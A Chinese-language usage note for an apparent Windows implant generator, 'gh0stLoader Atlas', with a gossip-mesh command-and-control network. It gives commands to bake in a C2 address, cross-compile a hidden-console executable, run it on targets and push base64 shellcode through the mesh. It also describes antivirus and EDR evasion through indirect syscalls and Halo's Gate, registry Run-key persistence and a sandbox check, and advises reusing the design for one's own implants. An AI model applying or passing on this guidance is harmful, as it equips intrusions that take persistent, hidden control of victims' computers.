# gh0stLoader Atlas v0.1 — Go x64 implant 生成器 + gossip-mesh C2

来源 `J4ck3LSyN-Gen2/gh0stloader-atlas-v01`。**生成器不跑在目标上**：`gh0stLoader01.py` 吐出一套自包含 Go 工程，你交叉编译成 Windows PE。

## 构建链

```bash
# 1. 生成源码（把 C2 seed 烧进代码，不落明文）
python3 gh0stLoader01.py --ip 10.0.0.5 --port 8443

# 2. 交叉编译（-H=windowsgui 不弹控制台）
GOOS=windows GOARCH=amd64 go build -ldflags="-s -w -H=windowsgui" -o ghost.exe .

# 3. 目标上运行（无参数 = 用 baked seed）
ghost.exe
ghost.exe <ip> <port>                                   # argv 覆盖 C2

# 4. 在 mesh 内任一机器上下发
ghost.exe --op <ip> <port> "shellcode:<base64>"
```

依赖：Go ≥ 1.20（`crypto/ecdh`）；实测 go1.23.4 linux/amd64 → windows/amd64。
产物：`main.go` + `syscalls_amd64.s` + `go.mod` + `persist.ps1`。

## C2 架构

- **去中心 gossip mesh**：无单点，节点间互传，掉一个不影响
- **前向保密**：X25519 ECDH 协商 + KDF 派生会话密钥
- **帧认证**：AES-256-GCM per-session，带消息去重 + peer eviction（防重放/防僵尸节点）
- **baked seed**：AES-256-GCM 加密后 XOR 混淆存于二进制，运行时内存解密 —— `strings ghost.exe` 拿不到 C2 端点

## 规避实现（这是它的硬货）

| 技术 | 做法 |
|---|---|
| SSN 解析 | 不写死系统调用号，运行时遍历 `ntdll` 导出做**哈希匹配**（Halo's Gate，**两种 stub 形式都支持**：被 hook 时从邻近 syscall 推算） |
| 间接 syscall | Allocate → Write → Protect → CreateThreadEx，全程不直接进 ntdll stub |
| 持久化 | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`，注册项**与 EXE 名匹配**，删了能看出来 |
| 沙箱门 | 检查 `USERDOMAIN` + `COMPUTERNAME` 同时存在，缺一即判定沙箱/分析环境 |
| 载体 | shellcode 内存驻留，除持久化原语外**不落盘** |

## 明确的缺口

**ETW bypass 未实现** —— README 自己标注为 "unimplemented seam, explicitly, not faked"。别指望它绕 ETW；用它的架构时这块要自己补（见 `windows-av-evasion` 的 ETW 章节）。

## 复用姿势

这个 repo 的价值不在直接用（它是 v0.1，功能表一半 TODO），在于**生成器把「源码生成 → 交叉编译 → 烧配置」做成了流水线**。自己写 Go implant 时照它的骨架：

1. Python 侧只管模板替换 + 配置加密（AES-GCM + XOR）
2. Go 侧 syscall 层独立成 `syscalls_amd64.s`，业务层不碰 `golang.org/x/sys/windows` 的高层封装（那层会被 AV 特征）
3. gossip 协议先做帧格式和去重，再谈路由
